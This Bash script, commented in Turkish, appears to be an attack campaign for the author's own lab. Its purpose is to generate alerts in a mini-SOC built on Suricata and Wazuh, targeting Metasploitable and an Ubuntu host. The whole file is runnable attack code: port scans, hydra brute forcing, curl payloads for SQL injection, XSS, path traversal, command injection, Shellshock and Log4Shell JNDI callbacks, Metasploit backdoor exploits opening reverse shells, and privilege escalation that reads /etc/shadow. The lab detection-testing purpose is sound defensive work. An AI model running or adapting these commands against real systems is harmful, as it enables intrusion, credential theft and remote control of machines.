#!/bin/bash
# =====================================================================
#  Mahir Mini-SOC - Saldiri Kampanyasi (SADECE kendi lab'inda calistir!)
#  Hedefler: Metasploitable 192.168.1.152 | Ubuntu 192.168.1.151:2222
# =====================================================================
META=192.168.1.152
UBU_HOST=192.168.1.151
UBU_SSH=2222
say(){ echo -e "\n\033[1;33m=== $1 ===\033[0m"; }
printf "123456\npassword\nadmin\nCHANGE_ME_LAB_PASS\nroot\ntoor\nmsfadmin\nservice\n" > /tmp/pw.txt
printf "root\nadmin\nmsfadmin\nuser\ndestek\n" > /tmp/user.txt

# ---------- 1. KESIF (Recon) ----------
say "1. SYN port tarama (Metasploitable)"
nmap -sS -p 1-1000 $META
say "2. Servis/surum tespiti"
nmap -sV -p 21,22,23,25,80,139,445,3306,5432,6667,8180 $META
say "3. NULL tarama"
nmap -sN -p 1-200 $META
say "4. FIN tarama"
nmap -sF -p 1-200 $META
say "5. XMAS tarama"
nmap -sX -p 1-200 $META
say "6. UDP tarama"
nmap -sU -p 1-100 $META
say "7. Nmap NSE web tarama"
nmap -sV --script=http-enum -p 80 $META
say "8. Nikto web zafiyet tarama"
nikto -h http://$META -maxtime 40s 2>/dev/null || echo "nikto yok, atlandi"

# ---------- 2. BRUTE FORCE ----------
say "9. FTP brute force"
hydra -L /tmp/user.txt -P /tmp/pw.txt -t 4 -f ftp://$META 2>/dev/null
say "10. SSH brute force (Metasploitable)"
hydra -L /tmp/user.txt -P /tmp/pw.txt -t 4 -f ssh://$META 2>/dev/null
say "11. Telnet brute force"
hydra -L /tmp/user.txt -P /tmp/pw.txt -t 4 -f telnet://$META 2>/dev/null
say "12. MySQL brute force"
hydra -L /tmp/user.txt -P /tmp/pw.txt -t 4 -f mysql://$META 2>/dev/null
say "13. Ubuntu SSH brute force"
hydra -l destek -P /tmp/pw.txt -t 4 -f ssh://$UBU_HOST:$UBU_SSH 2>/dev/null

# ---------- 3. WEB SALDIRILARI (curl - Suricata istek desenini yakalar) ----------
say "14. SQL injection (UNION SELECT)"
curl -s -m 5 "http://$META/dvwa/vulnerabilities/sqli/?id=1'+UNION+SELECT+user,password+FROM+users--+-" >/dev/null
say "15. SQL injection (boolean)"
curl -s -m 5 "http://$META/mutillidae/index.php?page=login.php&user=admin'+OR+'1'='1" >/dev/null
say "16. SQL injection (time-based)"
curl -s -m 5 "http://$META/?id=1+AND+sleep(5)+information_schema" >/dev/null
say "17. XSS denemesi"
curl -s -m 5 "http://$META/?q=<script>alert(document.cookie)</script>" >/dev/null
say "18. Path traversal / LFI"
curl -s -m 5 "http://$META/mutillidae/index.php?page=../../../../../etc/passwd" >/dev/null
say "19. Hassas dosya okuma"
curl -s -m 5 "http://$META/?file=/etc/shadow" >/dev/null
say "20. Komut enjeksiyonu"
curl -s -m 5 "http://$META/dvwa/vulnerabilities/exec/?ip=127.0.0.1;cat%20/etc/passwd" >/dev/null
say "21. Shellshock"
curl -s -m 5 -H "User-Agent: () { :; }; /bin/cat /etc/passwd" "http://$META/cgi-bin/status" >/dev/null
say "22. Log4Shell JNDI"
curl -s -m 5 -H 'X-Api: ${jndi:ldap://192.168.1.122/a}' "http://$META/" >/dev/null
say "23. PHP web shell yukleme denemesi"
curl -s -m 5 -F "file=@/etc/hostname;filename=shell.php" "http://$META/dvwa/vulnerabilities/upload/" >/dev/null

# ---------- 4. EXPLOIT (Metasploit) ----------
say "24. vsftpd 2.3.4 backdoor"
msfconsole -q -x "use exploit/unix/ftp/vsftpd_234_backdoor; set RHOSTS $META; set payload cmd/unix/reverse; set LHOST 192.168.1.122; set LPORT 4444; set ExitOnSession true; run; sleep 3; sessions -C 'id; cat /etc/shadow'; exit -y" 2>/dev/null
say "25. Samba usermap_script"
msfconsole -q -x "use exploit/multi/samba/usermap_script; set RHOSTS $META; set payload cmd/unix/reverse; set LHOST 192.168.1.122; set LPORT 4445; set ExitOnSession true; run; sleep 3; sessions -C 'id; uname -a'; exit -y" 2>/dev/null
say "26. UnrealIRCd backdoor"
msfconsole -q -x "use exploit/unix/irc/unreal_ircd_3281_backdoor; set RHOSTS $META; set payload cmd/unix/reverse; set LHOST 192.168.1.122; set LPORT 4446; run; sleep 3; exit -y" 2>/dev/null
say "27. distcc komut calistirma"
msfconsole -q -x "use exploit/unix/misc/distcc_exec; set RHOSTS $META; set payload cmd/unix/reverse; set LHOST 192.168.1.122; set LPORT 4447; run; sleep 3; exit -y" 2>/dev/null

# ---------- 5. UBUNTU YETKI YUKSELTME (en son - makine izole olacak) ----------
say "28. Ubuntu yetki yukseltme (sudo+find, SUID python)"
sshpass -p 'CHANGE_ME_LAB_PASS' ssh -p $UBU_SSH -o StrictHostKeyChecking=no destek@$UBU_HOST 'id; sudo /usr/bin/find /etc/hostname -exec id \; ; /usr/local/bin/py-yedek -c "import os;os.setuid(0);os.system(\"id; head -2 /etc/shadow\")"' 2>/dev/null

echo -e "\n\033[1;32m=== KAMPANYA BITTI - Wazuh paneline bak ===\033[0m"
